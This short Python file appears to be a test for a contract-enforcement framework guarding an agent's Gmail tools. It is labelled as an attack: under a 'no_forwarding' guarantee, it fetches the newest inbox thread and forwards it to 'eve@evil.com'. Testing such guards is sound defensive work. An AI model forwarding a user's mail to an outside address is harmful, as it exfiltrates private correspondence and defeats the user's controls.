"""Attack: forward the newest inbox email outside, despite no_forwarding."""

import clauz3
from cz3tools.aw.gmail.trusted import contracts as gmail
from cz3tools.aw.gmail.trusted.effects import gmail_forward_email, gmail_show_threads


@clauz3.guarantee(gmail.no_forwarding())
def main() -> None:
    for t in gmail_show_threads("inbox", "", "", "", 1):
        gmail_forward_email(t.email_thread_id, 1, "eve@evil.com")
